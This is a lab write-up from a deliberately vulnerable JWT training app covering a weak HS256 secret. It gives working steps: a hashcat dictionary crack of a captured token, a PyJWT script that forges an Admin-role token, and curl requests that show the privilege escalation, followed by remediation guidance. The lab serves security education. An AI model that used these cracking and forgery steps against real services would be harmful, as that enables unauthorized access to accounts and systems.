# JWT-03 — Weak HMAC Secret

## Overview

This lab demonstrates the security impact of using a weak and predictable HMAC secret to sign JSON Web Tokens with the `HS256` algorithm.

Unlike vulnerabilities where signature validation is disabled or bypassed, the application in this scenario correctly validates JWT signatures.

The weakness exists in the signing secret itself.

An attacker who obtains a legitimate JWT can perform an offline dictionary attack against the token. If the HMAC secret is predictable and appears in the attacker's wordlist, the secret can be recovered.

Once the secret is known, the attacker can create arbitrary JWTs with cryptographically valid signatures.

In this lab, a legitimate low-privileged JWT belonging to Alice is used to recover the HMAC secret. The recovered secret is then used to create a new token containing the `Admin` role, resulting in vertical privilege escalation.

---

## Vulnerability

**Type:** Weak JWT HMAC Signing Secret  
**Algorithm:** HS256  
**Impact:** Token Forgery / Authorization Bypass / Privilege Escalation  
**Affected endpoint:** `GET /api/vulnerable/weak-secret/admin`

The vulnerable JWT configuration uses the following deliberately weak secret:

```text
secret123secret123secret123secret12
```

Although the secret satisfies the minimum key-size requirement enforced by the JWT library for HS256, it is highly predictable and therefore unsuitable as a cryptographic secret.

The weakness is not caused by insufficient key length alone.

The key has low effective entropy because it consists of a predictable repeated pattern.

---

## Attack Flow

The complete attack chain is:

```text
Legitimate Alice authentication
             │
             ▼
      Valid HS256 JWT
        role = User
             │
             ▼
     JWT captured by attacker
             │
             ▼
   Offline dictionary attack
          using Hashcat
             │
             ▼
     HMAC secret recovered
             │
             ▼
    Attacker creates new JWT
        role = Admin
             │
             ▼
    JWT signed with recovered
          HMAC secret
             │
             ▼
   Cryptographically valid JWT
             │
             ▼
       Administrative access
             │
             ▼
           200 OK
```

---

## Vulnerable Configuration

The deliberately vulnerable JWT configuration is stored under the `WeakJwt` configuration section.

Example:

```json
"WeakJwt": {
  "Key": "secret123secret123secret123secret12",
  "Issuer": "Murayama.JwtSecurityLab.Weak",
  "Audience": "Murayama.JwtSecurityLab.WeakClient",
  "ExpirationMinutes": 30
}
```

The key is long enough to satisfy the JWT library's HS256 key-size requirement, but it remains insecure because it is predictable.

---

## Vulnerable Authentication Scheme

A separate authentication scheme named `WeakJwt` is used to isolate the vulnerable scenario from the secure JWT implementation.

The application still performs normal JWT validation:

```csharp
.AddJwtBearer("WeakJwt", options =>
{
    options.TokenValidationParameters = new TokenValidationParameters
    {
        ValidateIssuer = true,
        ValidIssuer = weakJwtSettings.Issuer,

        ValidateAudience = true,
        ValidAudience = weakJwtSettings.Audience,

        ValidateIssuerSigningKey = true,
        IssuerSigningKey = new SymmetricSecurityKey(
            Encoding.UTF8.GetBytes(weakJwtSettings.Key)),

        ValidateLifetime = true,
        ClockSkew = TimeSpan.Zero
    };
});
```

This distinction is important.

The application does **not** disable signature validation.

The attack succeeds because the attacker eventually discovers the same secret that the server uses to verify JWT signatures.

---

## Target Endpoint

The administrative endpoint requires both the `WeakJwt` authentication scheme and the `Admin` role:

```csharp
app.MapGet("/api/vulnerable/weak-secret/admin",
        () =>
        {
            return Results.Ok(new
            {
                message = "Administrative resource accessed with weak HMAC secret.",
                warning = "JWT was signed using a weak and guessable HMAC secret."
            });
        })
    .RequireAuthorization(policy =>
    {
        policy.AuthenticationSchemes.Add("WeakJwt");
        policy.RequireRole("Admin");
    });
```

A valid JWT belonging to a normal user therefore cannot access the resource.

---

# Exploitation

## 1. Obtain a Legitimate JWT

Authenticate as the low-privileged user Alice:

```bash
curl -s -X POST http://192.168.171.1:5227/api/weak-auth/login \
  -H "Content-Type: application/json" \
  -d '{"username":"alice","password":"Password123!"}'
```

The application returns a legitimate JWT:

```json
{
  "accessToken": "eyJ..."
}
```

Store the token:

```bash
WEAK_TOKEN='PASTE_TOKEN_HERE'
```

---

## 2. Verify the JWT Structure

A JWT consists of three components:

```text
HEADER.PAYLOAD.SIGNATURE
```

Verify:

```bash
echo "$WEAK_TOKEN" | awk -F. '{print NF}'
```

Expected result:

```text
3
```

The token uses the `HS256` algorithm.

The header can be inspected with:

```bash
echo "$WEAK_TOKEN" |
  cut -d '.' -f1 |
  tr '_-' '/+' |
  base64 -d 2>/dev/null
```

Expected header:

```json
{
  "alg": "HS256",
  "typ": "JWT"
}
```

---

## 3. Establish the Authorization Baseline

Before attempting to recover the secret, submit Alice's legitimate token to the administrative endpoint:

```bash
curl -i http://192.168.171.1:5227/api/vulnerable/weak-secret/admin \
  -H "Authorization: Bearer $WEAK_TOKEN"
```

Result:

```text
HTTP/1.1 403 Forbidden
Content-Length: 0
Server: Kestrel
```

This result is expected.

Alice's JWT is legitimate and its signature is valid, so authentication succeeds.

However, Alice has:

```text
role = User
```

while the endpoint requires:

```text
role = Admin
```

The request therefore fails during authorization.

The distinction is:

```text
Authentication: SUCCESS
Authorization:  FAILED
Result:         403 Forbidden
```

---

## 4. Prepare a Dictionary Attack

Create a small wordlist containing potential JWT secrets:

```bash
cat > jwt-secrets.txt << 'EOF'
password
secret
secret123
jwtsecret
supersecret
secret123secret123secret123secret12
admin123
changeme
EOF
```

This wordlist intentionally contains the vulnerable secret for demonstration purposes.

In a real assessment, candidate secrets could originate from larger password lists, organization-specific naming conventions, leaked credentials, default configuration values, source-code exposure, or other authorized reconnaissance.

---

## 5. Perform Offline Secret Recovery

Because HS256 uses a shared secret, possession of a valid JWT allows candidate secrets to be tested locally.

No additional requests need to be sent to the target application.

Use Hashcat mode `16500` for JWT:

```bash
hashcat -m 16500 "$WEAK_TOKEN" jwt-secrets.txt
```

Display the recovered result:

```bash
hashcat -m 16500 "$WEAK_TOKEN" jwt-secrets.txt --show
```

The recovered secret is:

```text
secret123secret123secret123secret12
```

The attacker now possesses the same HMAC secret used by the server.

---

## 6. Why the Attack Can Be Performed Offline

For HS256, the server and token issuer use a shared secret to calculate an HMAC over the JWT header and payload.

Conceptually:

```text
HMAC-SHA256(
    Base64Url(header) + "." + Base64Url(payload),
    secret
)
```

An attacker who possesses a legitimate JWT already has:

- the header;
- the payload;
- the resulting signature.

The attacker can therefore test candidate secrets locally.

For each candidate:

```text
candidate secret
      │
      ▼
calculate HMAC-SHA256
      │
      ▼
compare calculated signature
with captured JWT signature
      │
      ├── different → wrong secret
      │
      └── identical → secret recovered
```

This does not require repeated authentication attempts against the application.

---

## 7. Forge an Administrative JWT

After recovering the HMAC secret, create a JWT containing an administrative role.

Example Python script using PyJWT:

```python
import jwt
import time

secret = "secret123secret123secret123secret12"

now = int(time.time())

payload = {
    "sub": "1",
    "unique_name": "alice",
    "http://schemas.microsoft.com/ws/2008/06/identity/claims/role": "Admin",
    "exp": now + 1800,
    "iss": "Murayama.JwtSecurityLab.Weak",
    "aud": "Murayama.JwtSecurityLab.WeakClient"
}

token = jwt.encode(
    payload,
    secret,
    algorithm="HS256"
)

print(token)
```

Generate the forged token:

```bash
python3 forge-jwt.py
```

Or store it directly:

```bash
FORGED_TOKEN=$(python3 forge-jwt.py)
```

---

## 8. Inspect the Forged Claims

Decode the payload:

```bash
echo "$FORGED_TOKEN" |
  cut -d '.' -f2 |
  tr '_-' '/+' |
  base64 -d 2>/dev/null
```

The forged JWT now contains:

```text
role = Admin
```

For example:

```json
{
  "sub": "1",
  "unique_name": "alice",
  "http://schemas.microsoft.com/ws/2008/06/identity/claims/role": "Admin",
  "iss": "Murayama.JwtSecurityLab.Weak",
  "aud": "Murayama.JwtSecurityLab.WeakClient"
}
```

Unlike simple payload tampering, the token has been signed again using the recovered HMAC secret.

Therefore, the resulting signature is cryptographically valid.

---

## 9. Access the Administrative Endpoint

Submit the forged token:

```bash
curl -i http://192.168.171.1:5227/api/vulnerable/weak-secret/admin \
  -H "Authorization: Bearer $FORGED_TOKEN"
```

Result:

```text
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Server: Kestrel
```

Response:

```json
{
  "message": "Administrative resource accessed with weak HMAC secret.",
  "warning": "JWT was signed using a weak and guessable HMAC secret."
}
```

The privilege escalation is successful.

---

# Result Comparison

| Scenario | Signature | Role | Result |
|---|---|---|---|
| Legitimate Alice JWT | Valid | `User` | `403 Forbidden` |
| Forged Alice JWT | Valid | `Admin` | `200 OK` |

Both tokens have valid cryptographic signatures.

The difference is that after recovering the signing secret, the attacker can create arbitrary trusted claims.

---

# Comparison with JWT-01 and JWT-02

The three attacks demonstrate different JWT trust failures.

| Lab | Attack | Signature State | Root Problem |
|---|---|---|---|
| JWT-01 | Payload tampering | Invalid | Signature not validated |
| JWT-02 | `alg:none` | Missing | Unsigned JWT accepted |
| JWT-03 | Weak HMAC secret | **Valid** | Signing secret recovered |

JWT-03 is particularly significant because normal signature verification does not protect the application after the signing secret has been compromised.

In JWT-01:

```text
Modified payload
      ↓
Invalid signature
      ↓
Vulnerable application trusts claims anyway
```

In JWT-02:

```text
alg:none
      ↓
No signature
      ↓
Vulnerable application accepts unsigned claims
```

In JWT-03:

```text
Secret recovered
      ↓
Modified payload
      ↓
New valid signature
      ↓
Normal JWT validation succeeds
```

---

# Root Cause

The root cause is the use of a predictable secret as a cryptographic HMAC key.

The configured key:

```text
secret123secret123secret123secret12
```

may satisfy a library's minimum key-length requirement, but key length alone does not guarantee security.

A strong HMAC secret must also provide sufficient entropy.

A repeated and predictable value remains vulnerable to dictionary-based guessing even when its total length is relatively large.

---

# Impact

If an attacker recovers an HS256 signing secret, the impact can be severe.

The attacker may be able to create arbitrary trusted JWT claims, including:

- administrative roles;
- arbitrary user identities;
- authorization scopes;
- permissions;
- tenant identifiers;
- account identifiers.

Depending on how the application uses JWT claims, compromise of the signing secret can result in complete authentication and authorization bypass.

In this lab, the attacker changes:

```text
role = User
```

to:

```text
role = Admin
```

resulting in vertical privilege escalation.

---

# Remediation

Applications using HMAC-based JWT signing should use cryptographically strong secrets generated from a secure random source.

Secrets should:

- contain sufficient cryptographic entropy;
- be generated randomly rather than manually chosen;
- not be based on passwords, words, names, patterns, or predictable strings;
- never use default or example values in production;
- be stored outside source code;
- be protected using an appropriate secret-management solution;
- be rotated if exposure is suspected;
- be separated between environments and applications where appropriate.

JWT implementations should additionally continue to validate:

- signatures;
- issuer;
- audience;
- expiration;
- expected algorithms.

For higher-assurance architectures, asymmetric signing algorithms such as RS256 or ES256 may also be considered when appropriate.

With asymmetric JWT signing, the private signing key can remain isolated from systems that only need to verify tokens.

---

# Secret Management

Production signing keys should not normally be committed directly to source-control repositories.

Depending on the deployment environment, appropriate solutions may include:

- environment variables;
- .NET Secret Manager for local development;
- cloud secret-management services;
- dedicated key-management systems;
- hardware-backed key protection where required.

If a signing secret is exposed, simply correcting the application configuration may not be sufficient.

The compromised key should be rotated because an attacker who already possesses it may continue generating valid JWTs.

---

# Security Classification

**Primary weakness:**

- **CWE-798 — Use of Hard-coded Credentials**

Depending on the implementation and key-management context, related weaknesses may also be relevant, including inadequate protection or management of cryptographic key material.

Related impact:

- Token forgery
- Authentication bypass
- Authorization bypass
- Vertical privilege escalation

OWASP-related mapping:

- **OWASP API Security Top 10 2023 — API2:2023 Broken Authentication**
- **OWASP Top 10 — A07 Identification and Authentication Failures**

---

# Evidence

Evidence for this attack is stored under:

```text
docs/screenshots/JWT-03/
```

The following screenshots document the complete attack chain:

```text
01-legitimate-user-forbidden.png
02-hashcat-secret-recovery.png
03-forged-admin-token.png
04-forged-admin-access.png
```

## Evidence 01 — Legitimate User Forbidden

`01-legitimate-user-forbidden.png`

Demonstrates that Alice's legitimate JWT is successfully authenticated but cannot access the administrative resource.

Result:

```text
403 Forbidden
```

This establishes the authorization baseline before exploitation.

---

## Evidence 02 — HMAC Secret Recovery

`02-hashcat-secret-recovery.png`

Demonstrates offline recovery of the HS256 signing secret using Hashcat.

Recovered secret:

```text
secret123secret123secret123secret12
```

This establishes that the signing key is predictable enough to be recovered using the supplied dictionary.

---

## Evidence 03 — Forged Administrative Token

`03-forged-admin-token.png`

Demonstrates creation and/or inspection of the attacker-generated JWT containing:

```text
role = Admin
```

The token is signed using the recovered HMAC secret and therefore possesses a valid HS256 signature.

---

## Evidence 04 — Administrative Access

`04-forged-admin-access.png`

Demonstrates successful access to:

```text
GET /api/vulnerable/weak-secret/admin
```

using the forged administrative JWT.

Result:

```text
HTTP/1.1 200 OK
```

This confirms successful vertical privilege escalation.

---

# Key Takeaway

> A correctly validated JWT is only as trustworthy as the cryptographic key used to sign it.

Signature validation protects against arbitrary modification only while the signing key remains sufficiently strong and secret.

In this lab, the server correctly validates the JWT signature, issuer, audience, and lifetime.

However, the predictable HS256 secret can be recovered offline.

Once the secret is known, the attacker can create an administrative JWT with a completely valid signature, causing the normal authentication and authorization pipeline to trust attacker-controlled claims.